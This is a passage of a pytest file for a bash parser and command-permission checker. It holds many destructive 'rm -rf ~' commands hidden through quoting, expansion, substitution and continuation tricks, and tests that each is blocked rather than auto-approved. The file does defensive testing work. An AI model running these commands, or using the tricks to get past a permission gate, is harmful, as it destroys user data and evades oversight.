        _assert_pre(ws, cmd, "block")
        _assert_never_auto_anywhere(ws, cmd)


def test_a2_spans_come_from_where_the_tokenizer_read_them():
    """The tree holds exactly the live spans: a single-quoted `$( )` or
    backtick is text, a live one is a command, wherever the word sits."""
    assert _names("echo '$(rm -rf ~)'") == ["echo"]
    assert _names("echo '`rm -rf ~`'") == ["echo"]
    assert _names("X='$(date)' ls") == ["ls"]
    assert _names("echo '`'\"`date`\"") == ["echo", "date"]
    assert _names("echo '$(true #'\"$(date)\"'\n)'") == ["echo", "date"]
    assert _names("cat <<< '$(x)'\"$(date)\"") == ["cat", "date"]
    assert _names("cat < '`'\"`date`\"") == ["cat", "date"]
    # An unquoted here-document body is raw text and is still scanned.
    assert _names("cat <<EOF\n'$(date)'\nEOF") == ["cat", "date"]


def test_a2_backslash_escapes_inside_backticks_are_read_as_bash_reads_them():
    """Inside backticks bash removes a backslash before `$`, a backtick or a
    backslash before running the text, so an escaped inner backtick pair is a
    nested substitution that runs."""
    assert _names(r"echo `echo \`date\``") == ["echo", "echo", "date"]
    assert _names(r"echo `echo \$(date)`") == ["echo", "echo", "date"]


@pytest.mark.parametrize("command", [
    "echo '$(date)'",
    "echo 'a `b` c'",
    "grep -n '$(' README.md",
    "X='$(date)' ls",
    "echo '$(rm -rf ~)'",                  # text, not a command: nothing runs
    "echo '`rm -rf ~`'",
])
def test_a2_single_quoted_syntax_is_text_not_a_command(ws, command):
    d = _pre(ws, command)
    assert d.tier is PermissionTier.SAFE_AUTO, (command, d.tier, d.reason)
    assert _final(ws, command, "code").tier is PermissionTier.SAFE_AUTO, command


def test_a2_an_escaped_backtick_inside_arithmetic_is_literal(ws):
    r"""Measured (GNU bash 5.2.37, harmless echo probe): in `$(( 1 + \` + `cmd` ))`
    the escaped backtick is text and `cmd` runs."""
    cmd = r"echo $(( 1 + \` + `rm -rf ~` + 0 ))"
    _assert_pre(ws, cmd, "block")
    _assert_never_auto_anywhere(ws, cmd)


def test_a2_backslash_dquote_in_backticks_follows_the_context(ws):
    """Measured (GNU bash 5.2.37, echo probes): bash removes the backslash in
    `\\"` inside backticks ONLY when the backticks sit in double quotes; in an
    unquoted word, a here-document body or arithmetic the `\\"` stays, so the
    text between two of them is commands."""
    assert _names('echo "`echo \\"; date; \\"`"') == ["echo", "echo"]
    assert "date" in _names('echo `echo \\"; date; \\"`')
    assert "date" in _names('cat <<EOF\n`echo \\"; date; \\"`\nEOF')
    for cmd in ('echo `echo \\"; rm -rf ~; \\"`',
                'cat <<EOF\n`echo \\"; rm -rf ~; \\"`\nEOF',
                'echo $(( `echo \\"; rm -rf ~; \\"` + 1 ))'):
        _assert_pre(ws, cmd, "block")
        _assert_never_auto_anywhere(ws, cmd)


# ---------------------------------------------------------------------------
# Addendum 3 (both reviews NEEDS_REVISION). Bash measured with harmless `echo`
# / `printf` probes, GNU bash 5.2.37 (msys), 2026-09-27:
#   * `${ ... }` is one unit: in `"$(echo ${x:-)}; echo IN)"` the `)` inside
#     `${ }` does not close the `$( )`, and `echo IN` runs inside it; in
#     `"${x:-"'"}"` the inner `"'"` is a nested quote, so the `'` opens nothing.
#     bash does NOT count a nested bare `{`: `${x:-{a}b}` prints `{ab}`.
#   * a substitution at the start of a word does not end the word:
#     `$(echo a)#` prints `a#`, `` `echo b`# `` prints `b#`, `<(true)x` is
#     `/dev/fd/63x`, and `a<(true)` / `a>(...)` are ONE word each.
#   * `''` before a backtick starts the word: `''`echo echo` hi` runs `echo hi`.
#   * backslash-newline disappears: `echo hi; \<NL> echo RAN` runs `echo RAN`.
#   * `"" echo hi` runs a program named `` (command not found).
# ---------------------------------------------------------------------------

_A3_S1 = '"$(echo ${x:-)}; rm -rf ~)"'
_A3_S2 = '"${x:-"\'"}"'                     # shell text: "${x:-"'"}"

A3_S_ROWS = [
    # S1: a `)` inside `${ }` inside `$( )`.
    ("S1-arg", f"echo {_A3_S1}", "stop"),
    ("S1-unquoted", "echo $(echo ${x:-)}; rm -rf ~)", "stop"),
    ("S1-assign", f"X={_A3_S1} ls", "stop"),
    ("S1-export", f"export X={_A3_S1}", "stop"),
    ("S1-redirect", f"cat < {_A3_S1}", "stop"),
    ("S1-herestring", f"cat <<< {_A3_S1}", "stop"),
    ("S1-nested", f'echo "$(echo {_A3_S1})"', "stop"),
    ("S1-heredoc-body", "cat <<EOF\n$(echo ${x:-)}; rm -rf ~)\nEOF", "stop"),
    ("S1-arith", "echo $(( ${x:-)} + 1 )); rm -rf ~ #)", "stop"),
    ("S1-backtick", "echo `echo ${x:-)}; rm -rf ~`", "stop"),
    # S2: a quote inside `${ }` inside double quotes.
    ("S2-arg", f"echo {_A3_S2}; rm -rf ~ #'", "stop"),
    ("S2-unquoted", "echo ${x:-\"'\"}; rm -rf ~ #'", "stop"),
    ("S2-assign", f"X={_A3_S2}; rm -rf ~ #'", "stop"),
    ("S2-redirect", f"cat < {_A3_S2}; rm -rf ~ #'", "stop"),
    ("S2-herestring", f"cat <<< {_A3_S2}; rm -rf ~ #'", "stop"),
    ("S2-nested", f"echo \"$(echo {_A3_S2}; rm -rf ~ #'\n)\"", "stop"),
    ("S2-single", "echo \"${x:-'}\"; rm -rf ~ #'\"", "stop"),
    # A bare `{` inside `${ }` (bash does not nest it) and nested `${ }`.
    ("S-brace", "echo \"${x:-{a}\"; rm -rf ~ #}\"", "stop"),
    ("S-nested-param", "echo \"${x:-${y:-)}}\"; rm -rf ~ #)\"", "stop"),
]

A3_C1_ROWS = [
    # C1: a word that STARTS with a substitution goes on past it.
    ("C1-dollar", "echo $(true)#; rm -rf ~", "block"),
    ("C1-backtick", "echo `true`#; rm -rf ~", "block"),
    ("C1-procsub-in", "cat <(true)#; rm -rf ~", "block"),
    ("C1-procsub-out", "echo >(true)#; rm -rf ~", "block"),
    ("C1-arith", "echo $((1))#; rm -rf ~", "block"),
    ("C1-progword", "$(true)#; rm -rf ~", "block"),
    ("C1-assign", "X=$(true)#; rm -rf ~", "block"),
    ("C1-redirect", "cat < $(true)#; rm -rf ~", "block"),
    ("C1-herestring", "cat <<< $(true)#; rm -rf ~", "block"),
    ("C1-nested", "echo \"$(echo $(true)#; rm -rf ~)\"", "block"),
    ("C1-pipeline", "echo `true`# | cat; rm -rf ~", "block"),
]

A3_C2_ROWS = [
    # C2: an empty quoted run starts the word, so the program is computed.
    ("C2-verbatim", "''`echo rm` -rf ~", "stop"),
    ("C2-dq", '""$(echo rm) -rf ~', "stop"),
    ("C2-ansi", "$''`echo rm` -rf ~", "stop"),
    ("C2-locale", '$""$(echo rm) -rf ~', "stop"),
    ("C2-procsub", "''<(echo rm) -rf ~", "stop"),
    ("C2-assign-prefix", "X=1 ''`echo rm` -rf ~", "stop"),
    ("C2-nested", "echo \"$(''`echo rm` -rf ~)\"", "stop"),
]

A3_C3_ROWS = [
    # C3: a line continuation is not a word; an empty program word is unreadable.
    ("C3-verbatim", "echo hi; \\\n rm -rf ~", "block"),
    ("C3-leading", "\\\nrm -rf ~", "block"),
    ("C3-twice", "echo hi; \\\n\\\n rm -rf ~", "block"),
    ("C3-nested", "echo \"$(echo hi; \\\n rm -rf ~)\"", "block"),
    ("C3-empty-dq-name", '"" rm -rf ~', "stop"),
    ("C3-empty-sq-name", "'' rm -rf ~", "stop"),
    ("C3-empty-name-net", f"'' {NET}", "stop"),
]

A3_C10_ROWS = [
    # C10: an exception in the walk is a parse failure, never a partial list.
    ("C10-verbatim", "echo; " + "{x," * 1200 + "x" + "}" * 1200 + "; rm -rf ~", "stop"),
    ("C10-alone", "{x," * 1200 + "x" + "}" * 1200, "card"),
    ("C10-head", "{rm," * 200 + "-rf,~" + "}" * 200, "stop"),
]

A3_ROWS = A3_S_ROWS + A3_C1_ROWS + A3_C2_ROWS + A3_C3_ROWS + A3_C10_ROWS


@pytest.mark.parametrize("shape,command,expect", A3_ROWS,
                         ids=[s for s, _c, _e in A3_ROWS])
def test_a3_fail_open_trace_is_carded_or_blocked_in_every_mode(ws, shape, command, expect):
    _assert_pre(ws, command, expect)
    _assert_never_auto_anywhere(ws, command)


@pytest.mark.parametrize("command", [
    "echo ${x:-y}",
    'echo "${x:-y}"',
    "echo ${#x}",
    'echo "${HOME}/notes.txt"',
    'echo "${x:-$(echo y)}"',
    'echo "$(true)"',
    "echo '$(rm -rf ~)'",
    "echo $(echo a)foo",
    "echo `echo a`b",
    "ls $(pwd)",                          # a word-initial span is now an argument
    "echo hi; \\\n echo there",
    "echo '' x",
])
def test_a3_benign_neighbours_stay_card_free(ws, command):
    d = _pre(ws, command)
    assert d.tier is PermissionTier.SAFE_AUTO, (command, d.tier, d.reason)
    assert _final(ws, command, "code").tier is PermissionTier.SAFE_AUTO, command


def _pairs(cmd):
    return collect_cmd_pairs(parse_bash_command(cmd).root)


def test_a3_a_word_starting_with_a_substitution_is_one_argv_entry():
    for cmd, arg in (("echo $(true)foo", "$(true)foo"),
                     ("echo `true`#x", "`true`#x"),
                     ("cat <(true)x", "<(true)x"),
                     ("echo a<(true)", "a<(true)"),
                     ("echo $((1))#", "$((1))#")):
        assert _pairs(cmd)[0] == ("echo" if cmd.startswith("echo") else "cat", (arg,)), cmd
    assert _names("echo $(date)foo") == ["echo", "date"]


def test_a3_param_expansion_is_read_as_one_unit():
    """A live substitution inside `${ }` is still a command; a `${ }` holding a
    quote, a paren or a bare brace cannot be read bash-exactly and fails closed."""
    assert _names("echo ${x:-$(date)}") == ["echo", "date"]
    assert _names('echo "${x:-`date`}"') == ["echo", "date"]
    assert _names("echo ${x:-${y:-$(date)}}") == ["echo", "date"]
    for cmd in ('echo "${x:-"q"}"', "echo ${x:-)}", "echo ${x:-(}", "echo ${x:-{a}b}",
                "echo ${x", 'echo "${x"', "cat <<EOF\n${x:-')'}\nEOF"):
        assert parse_bash_command(cmd).parse_failed, repr(cmd)


def test_a3_no_empty_word_token_and_no_empty_program():
    from server.engine_rebuild.bash_parser.tokenizer import TOK_WORD, _Tokenizer
    toks = _Tokenizer("\\\nls \\\n -l").run()
    assert [t[1] for t in toks if t[0] == TOK_WORD] == ["ls", "-l"]
    assert _Tokenizer("''`echo rm` x").run()[0][1] == "`echo rm`"
    for cmd in ('"" rm -rf ~', "'' x", "$'' x"):
        assert parse_bash_command(cmd).parse_failed, cmd
    assert not parse_bash_command("echo '' x").parse_failed


def test_a3_the_pair_walk_never_returns_a_partial_list(monkeypatch):
    """An exception inside the walk propagates (no partial pairs), and the parse
    entry point turns it into a parse failure -- the never_auto card."""
    from server.engine_rebuild.bash_parser import walker
    deep = "echo; " + "{x," * 1200 + "x" + "}" * 1200 + "; rm -rf ~"
    assert parse_bash_command(deep).parse_failed

    def boom(_cmd, _depth=0):
        raise RuntimeError("walk failed")
    ok = parse_bash_command("{a,b}; rm -rf ~")
    monkeypatch.setattr(walker, "_expand_brace_list", boom)
    with pytest.raises(RuntimeError):
        walker.collect_cmd_pairs(ok.root)
    assert parse_bash_command("{a,b}; rm -rf ~").parse_failed


def test_a3_tokenizer_run_is_within_the_function_limit():
    """sec-9: a function is ~120 lines at most."""
    import inspect
    from server.engine_rebuild.bash_parser.tokenizer import _Tokenizer
    assert len(inspect.getsource(_Tokenizer.run).splitlines()) <= 120


# Was a strict xfail left for permsafe-B; fixed there (item 3: a variable
# program word is worked out only when it runs -> a bypass-proof card).
@pytest.mark.parametrize("command", ["X=rm; $X -rf ~", '"$X" -rf ~', "${X} -rf ~"])
def test_a3_note_a_variable_program_word_is_never_auto(ws, command):
    _assert_pre(ws, command, "stop")
    _assert_never_auto_anywhere(ws, command)


def test_a3_walker_kinds_come_from_the_parser_constants():
    from server.engine_rebuild.bash_parser import parser, tokenizer, walker
    assert walker.SUBSTITUTION_KINDS == {
        tokenizer.KIND_DOLLAR_PAREN, tokenizer.KIND_BACKTICK,
        tokenizer.KIND_PROC_SUB_IN, tokenizer.KIND_PROC_SUB_OUT}
    assert walker.HIDING_KINDS == walker.SUBSTITUTION_KINDS | {
        parser.KIND_HEREDOC_TAIL, parser.KIND_EVAL, parser.KIND_ALIAS}
